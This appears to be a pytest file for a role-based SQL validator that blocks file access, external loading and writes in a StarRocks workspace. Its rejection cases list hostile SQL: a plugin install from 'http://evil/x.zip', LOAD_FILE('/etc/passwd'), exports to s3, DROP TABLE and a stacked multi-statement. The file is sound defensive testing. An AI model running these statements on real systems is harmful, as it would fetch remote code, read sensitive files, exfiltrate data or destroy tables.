"""SQL Workspace: DE is read-only, and nobody reads or writes files through it.

Before: admin and DE could run any single statement against the lake with the
platform's StarRocks account (DROP TABLE included), and SELECT … INTO OUTFILE
or FILES() could push a result to, or read a file from, object storage with
the platform's credentials.
"""
import pytest

from app.core.exceptions import ForbiddenException, ValidationException
from app.services.sql_validator import validate_for_role


@pytest.mark.parametrize("sql", [
    "SELECT * FROM t INTO OUTFILE 's3://bucket/x' PROPERTIES ('aws.s3.access_key'='a')",
    "SELECT * FROM FILES('path'='s3://bucket/a.parquet', 'format'='parquet')",
    "EXPORT TABLE t TO 's3://bucket/x'",
    "LOAD LABEL db.l1 (DATA INFILE('s3://b/x') INTO TABLE t)",
    "SUBMIT TASK AS INSERT INTO t SELECT 1",
    "INSTALL PLUGIN FROM 'http://evil/x.zip'",
    "CREATE ROUTINE LOAD db.j ON t FROM KAFKA ('kafka_topic'='x')",
    "SELECT LOAD_FILE('/etc/passwd')",
])
@pytest.mark.parametrize("roles", [["admin"], ["de"], ["da"]])
def test_file_and_external_statements_are_refused_for_every_role(sql, roles):
    with pytest.raises(ForbiddenException):
        validate_for_role(sql, roles)


@pytest.mark.parametrize("sql", [
    "DROP TABLE iceberg_catalog.raw.T",
    "INSERT INTO t SELECT 1",
    "DELETE FROM t WHERE 1=1",
    "TRUNCATE TABLE t",
    "ALTER TABLE t ADD COLUMN c INT",
    "SET GLOBAL query_timeout = 1",
])
def test_de_is_read_only(sql):
    with pytest.raises(ForbiddenException):
        validate_for_role(sql, ["de"])


@pytest.mark.parametrize("sql", [
    "SELECT 1",
    "WITH x AS (SELECT 1 AS a) SELECT a FROM x",
    "EXPLAIN SELECT * FROM t",
    "SHOW TABLES",
    "DESCRIBE t",
])
def test_de_can_read_and_inspect(sql):
    validate_for_role(sql, ["de"])


def test_admin_keeps_single_statements():
    validate_for_role("ANALYZE TABLE t", ["admin"])


def test_multi_statement_is_refused_for_admin_too():
    with pytest.raises(ValidationException):
        validate_for_role("SELECT 1; DROP TABLE t", ["admin"])


def test_analysts_only_select():
    validate_for_role("SELECT 1", ["da"])
    with pytest.raises(ForbiddenException):
        validate_for_role("SHOW TABLES", ["da"])
